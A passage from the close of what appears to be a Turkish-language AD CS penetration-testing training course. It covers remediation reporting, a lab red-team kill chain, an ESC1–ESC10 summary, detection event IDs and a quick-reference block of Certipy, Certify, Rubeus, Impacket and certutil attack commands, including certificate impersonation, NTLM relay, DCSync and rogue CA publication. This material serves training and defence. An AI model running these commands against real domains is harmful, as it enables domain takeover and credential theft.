- Loglama eksiksizliği: bunun çalışması için CA denetim günlüğü etkin olmalıdır
- Yanlış pozitif (false positive) riski: meşru kullanıcıların cazip şablon adlarıyla kafasının karışması (dahili olarak çok bariz olmayan adlar kullanın)
- Honey-template tetiklemelerine otomatik yanıt için SOAR entegrasyonu

---

### Adım 49 — Profesyonel Düzeyde İyileştirme Raporları Yazma

**Açıklama:**
Karmaşık AD CS istismar zincirlerini CISO, güvenlik mühendisliği ve sistem yöneticisi kitlelerine uygun, yapılandırılmış ve iş dünyasına hazır iyileştirme (remediation) belgelerine dönüştürün. Her bulgu şunları içermelidir: yönetici özeti (teknik olmayan dilde iş riski), teknik açıklama (kesin zafiyet mekaniği), yeniden üretme adımları (dahili doğrulama için), vektör dizesiyle birlikte CVSS v3.1 puanı, etkilenen varlıklar (CA adları, şablon adları), iyileştirme adımları (komutlarla birlikte belirli GPO, kayıt defteri ve ACL değişiklikleri) ve doğrulama prosedürü (düzeltmenin işe yaradığının nasıl teyit edileceği). Yetkinlik referansı olarak SpecterOps araştırmalarına ve Microsoft KB makalelerine atıfta bulunun.

**Temel Kavramlar:**
- AD CS zafiyetleri için CVSS v3.1 puanlaması
  - ESC1: tipik olarak CVSS 9.8 (AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H)
- Etkilenen varlık listesi: CA sunucu adı, şablon adı, etkilenen kullanıcılar
- Microsoft KB referansları: KB5014754 (güçlü eşleme), KB5005413 (PetitPotam)
- SpecterOps araştırması: "Certified Pre-Owned" teknik raporu (Haziran 2021)
- Risk derecelendirme seviyeleri: Kritik / Yüksek / Orta / Düşük
- İyileştirme öncelik matrisi: efor ve risk azaltma dengesi
- Düzeltme kanıtı olarak öncesi/sonrası Certipy çıktıları
- Yönetici özeti: "Herhangi bir domain hesabına sahip bir saldırgan, yöneticiler dahil herhangi bir çalışanı taklit eden bir sertifika elde edebilir"
- Teknik ek: ham Certipy çıktısı, istismar kanıtı ekran görüntüleri
- SLA önerileri: Kritik bulguların 24–72 saat içinde yamalanması

---

### Adım 50 — Tam Kapsamlı Active Directory Sızma Testi Simülasyonu

**Açıklama:**
Sıkılaştırılmış laboratuvarınızda tüm aşamaları uçtan uca simüle edilmiş bir kırmızı takım (red team) operasyonunda birleştirin. Senaryo: standart bir domain kullanıcısını (yönetici hakkı yok) oltalama ile ele geçirdiniz. Tam saldırı zincirini (kill chain) uygulayın: LDAP keşfi → Certipy taraması → ESC1 sertifika talebi → PKINIT Administrator → DCSync → `krbtgt` hash → Golden Ticket. Ardından karmaşıklık katmanları ekleyin: EDR simülasyonlu domain ortamı, sıkılaştırılmış şablon ACL'leri, etkinleştirilmiş EPA (ESC8 atlatmasını zorunlu kılar), ESC7→ESC6 zincirlemesi gerektiren senaryolar. Her aşamadaki tespit fırsatlarını belgeleyin, her adım için tespit kuralları yazın ve ilk erişimden DA'ya kadar geçen kalış süresini (dwell time) ölçün.

**Temel Kavramlar:**
- Tam saldırı zinciri (kill chain): Phish → Keşif → ESC istismarı → PKINIT → DCSync → Kalıcılık
- İhlal varsayımı (assumed breach) başlangıç noktası: standart domain kullanıcı kimlik bilgileri
- EDR simülasyonu: Windows Defender, AMSI, PowerShell Constrained Language Mode
- Tespit ölçümü: hangi adımların Event ID / SIEM alarmları ürettiği
- Kalış süresi (dwell time) ölçümü: ilk kimlik bilgisinden Domain Admin'e kadar geçen süre
- Mor takım (purple team) tatbikatı: saldırgan uygularken savunma ekibi izler
- MITRE ATT&CK eşlemesi: T1649 (Steal or Forge Authentication Certificates)
- T1550.001 (Use Alternate Authentication Material: Pass the Hash)
- T1003.003 (OS Credential Dumping: NTDS)
- İyileştirme doğrulaması: kapanışı teyit etmek için her düzeltmeden sonra Certipy'ı yeniden çalıştırma
- Nihai teslimat: zaman çizelgesi, bulgular ve düzeltmelerle birlikte tam operasyon raporu

---

## Hızlı Referans — ESC Zafiyet Özeti

| ESC | Ad | Temel Koşul | İstismar Yöntemi |
|-----|----|-------------|------------------|
| ESC1 | Enrollee Supplies Subject | `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` + Auth EKU + düşük yetkili kayıt | Sertifika talebi sırasında SAN içine yönetici UPN'si enjekte etme |
| ESC2 | Any Purpose EKU | Şablonda Any Purpose / EKU yok | ESC1 olarak (SAN izni varsa) veya ESC3 agent olarak kullanma |
| ESC3 | Enrollment Agent | Certificate Request Agent EKU alınabilir | İki aşamalı: agent sertifikası al → yönetici adına kayıt yap |
| ESC4 | Şablon ACL İstismarı | Şablon nesnesi üzerinde WriteDacl/WriteOwner/GenericWrite | Şablonu ESC1 koşullarına değiştir, istismar et, geri yükle |
| ESC5 | PKI Nesnesi ACL İstismarı | PKI AD nesnelerinde yazma erişimi (NTAuthCerts, kapsayıcılar) | NTAuthCerts'a sahte CA ekle veya CA nesnelerini değiştir |
| ESC6 | CA Bayrak İstismarı | CA'da `EDITF_ATTRIBUTESUBJECTALTNAME2` etkin | Herhangi bir auth-EKU şablon talebine SAN enjekte etme |
| ESC7 | CA Admin/Officer Hakları | CA üzerinde `ManageCA` veya `ManageCertificates` hakları | ESC6 bayrağını etkinleştir (ManageCA) veya kendi talebini onayla (Officer) |
| ESC8 | Web Enrollment'a NTLM Relay | EPA olmadan HTTP üzerinde Web Enrollment | DC makine sertifikası almak için DC NTLM kimlik doğrulamasını `/certsrv/` adresine relay etme |
| ESC9 | Güvenlik Uzantısı Yok | Şablon `CT_FLAG_NO_SECURITY_EXTENSION` bayrağına sahip | SID uzantısı olmadan düzenlenen sertifika güçlü eşlemeyi atlatır |
| ESC10 | Zayıf Sertifika Eşlemesi | `CertificateMappingMethods` zayıf eşlemeye izin verir | DC üzerinde sertifika-hesap eşleme atlatması |

---

## Hızlı Referans — Kritik Araç Komutları

```bash
# === CERTIPY ===
certipy find -u user@domain.local -p pass -dc-ip IP -vulnerable -text
certipy req  -u user@domain.local -p pass -ca CA-Name -template TemplateName -upn admin@domain.local -dc-ip IP
certipy auth -pfx admin.pfx -dc-ip IP -username administrator -domain domain.local
certipy ca   -u officer@domain.local -p pass -ca CA-Name -enable-userspecifiedsan -dc-ip IP
certipy ca   -u officer@domain.local -p pass -ca CA-Name -issue-request <ID> -dc-ip IP
certipy relay -target http://ca-server/certsrv/certfnsh.asp -template DomainController

# === CERTIFY (Windows) ===
Certify.exe find /vulnerable
Certify.exe find /enrolleeSuppliesSubject
Certify.exe request /ca:"CA-Server\CA-Name" /template:"TemplateName" /altname:"administrator"
Certify.exe cas

# === RUBEUS (Windows) ===
Rubeus.exe asktgt /certificate:<base64pfx> /password:<pfxpass> /domain:domain.local /dc:IP /ptt
Rubeus.exe s4u /impersonateuser:administrator /self /ticket:<base64tgt>

# === IMPACKET ===
impacket-ntlmrelayx -t http://ca-server/certsrv/certfnsh.asp --adcs --template DomainController -smb2support
impacket-secretsdump -hashes ':NTLMhash' domain.local/administrator@DC-IP
impacket-secretsdump -hashes ':NTLMhash' -just-dc domain.local/DC$@DC-IP

# === OPENSSL ===
openssl x509 -in cert.pem -noout -text
openssl pkcs12 -export -out cert.pfx -inkey key.pem -in cert.pem
openssl pkcs12 -in cert.pfx -nocerts -out key.pem
openssl asn1parse -in cert.pem

# === CERTUTIL (Windows) ===
certutil -dump cert.pfx
certutil -getreg CA\EditFlags
certutil -getreg CA\InterfaceFlags
certutil -catemplates
certutil -v -template TemplateName
certutil -setreg CA\EditFlags +EDITF_ATTRIBUTESUBJECTALTNAME2
certutil -dspublish -f rogue.crt NTAuthCA
```

---

## Tespit İçin Kritik Olay Kimlikleri (Event IDs)

| Event ID | Kaynak | Açıklama |
|----------|--------|----------|
| 4886 | CA Sunucusu | Sertifika talebi alındı |
| 4887 | CA Sunucusu | Sertifika düzenlendi (talep eden, şablon, SAN bilgilerini içerir) |
| 4888 | CA Sunucusu | Sertifika talebi reddedildi |
| 4768 | DC | Kerberos TGT talebi (ön kimlik doğrulama türü 16 = PKINIT) |
| 4769 | DC | Kerberos servis bileti talebi |
| 5136 | DC | AD nesne özniteliği değiştirildi (şablon değişiklikleri = ESC4) |
| 4662 | DC | AD nesne erişim işlemi |
| 4624 | Herhangi | Hesap oturum açma (PKINIT TGT ile ilişkilendirin) |

---

## Temel Kaynaklar

- **SpecterOps "Certified Pre-Owned"** — Will Schroeder & Lee Christensen (Haziran 2021) — temel ESC1–ESC8 araştırması
- **Microsoft KB5014754** — Güçlü sertifika eşleme güncellemesi (Mayıs 2022)
- **RFC 4556** — PKINIT (Public Key Cryptography for Initial Authentication in Kerberos)
- **RFC 5280** — İnternet X.509 PKI Sertifika ve CRL Profili
- **MITRE ATT&CK T1649** — Steal or Forge Authentication Certificates
- **Certipy GitHub** — https://github.com/ly4k/Certipy
- **Certify GitHub** — https://github.com/GhostPack/Certify
- **Impacket GitHub** — https://github.com/SecureAuthCorp/impacket
- **BloodHound GitHub** — https://github.com/BloodHoundAD/BloodHound
